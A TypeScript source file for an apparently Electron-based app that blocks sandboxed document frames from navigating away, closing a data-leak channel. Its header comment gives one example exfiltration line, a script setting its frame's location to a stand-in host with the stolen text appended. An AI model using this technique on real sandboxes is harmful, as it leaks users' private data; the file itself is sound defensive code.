// wall-frame-guard.ts — keeps every walled frame on its own document (pages sharing task 18, design 4.2).
//
// WHY: the wall's policy stops a document FETCHING anything (connect-src 'none'), but nothing in a browser's policy stops a
// script navigating its OWN frame — `location = 'https://x.example/?' + whatItRead` carries text out in the address, and a
// sandbox allows it. Subframe navigations never reach the app's top-frame guard (will-navigate in main.ts), so main watches
// them here, the way office-frame-guard.ts and page-frame-guard.ts do.
//
// WHICH frames: a frame is remembered by its frameTreeNodeId the first time it navigates to a `ycwall:` address, and from
// then on it may only (a) re-request the SAME address (a reload) — nothing else. Remembering the id, not the name or
// the current address, means a document cannot step out through an in-between page. Frames NESTED inside a walled
// document (an embedded video in a preview) are not remembered: their loading is the document's business, bounded by
// its own frame-src.
// A navigation of the app's TOP window started by a walled frame is cancelled too (the sandbox already refuses it; this is
// the second lock).
import type { FrameNavigation, GuardFrame } from '../office/office-frame-guard';

const isWallUrl = (url: string): boolean => /^ycwall:/i.test(url);

function safe<T>(read: () => T, fallback: T): T {
  try { return read(); } catch { return fallback; }
}

/** Bounded: a long session opens many pages; the oldest ids are long gone. */
const MAX_KNOWN = 2000;

function inWallFrame(frame: GuardFrame | null | undefined, known: Set<number>): boolean {
  for (let f = frame ?? null, hops = 0; f && hops < 32; f = safe(() => f!.parent, null), hops++) {
    if (known.has(safe(() => f!.frameTreeNodeId, -1)) || isWallUrl(safe(() => f!.url, ''))) return true;
  }
  return false;
}

/** Decides one navigation. `known` holds the ids of frames that have loaded a wall address. */
export function blocksWallFrameNavigation(nav: FrameNavigation, known: Set<number>): boolean {
  if (nav.isMainFrame) return inWallFrame(nav.initiator, known);   // the app's own window is never steered by a walled frame
  const id = safe(() => nav.frame?.frameTreeNodeId ?? -1, -1);
  if (id < 0) return false;
  const current = safe(() => nav.frame?.url ?? '', '');
  if (isWallUrl(nav.url)) {
    if (known.has(id)) return nav.url !== current;               // a reload of the same document; another wall address is refused
    if (known.size >= MAX_KNOWN) known.delete(known.values().next().value as number);
    known.add(id);                                                // the first load
    return false;
  }
  if (known.has(id)) return true;                                  // a remembered wall frame going anywhere else
  return false;                                                    // some other frame: not this guard's business
}

/** Wires the guard to one window's webContents (secureAppWindow). */
export function sealWallFrames(contents: {
  on(event: 'will-frame-navigate', listener: (e: FrameNavigation & { preventDefault(): void }) => void): unknown;
}): void {
  const known = new Set<number>();
  contents.on('will-frame-navigate', (e) => {
    if (blocksWallFrameNavigation(e, known)) {
      e.preventDefault();
      console.warn(`[wall] blocked a walled frame from leaving its own document (${String(e.url).slice(0, 80)})`);
    }
  });
}
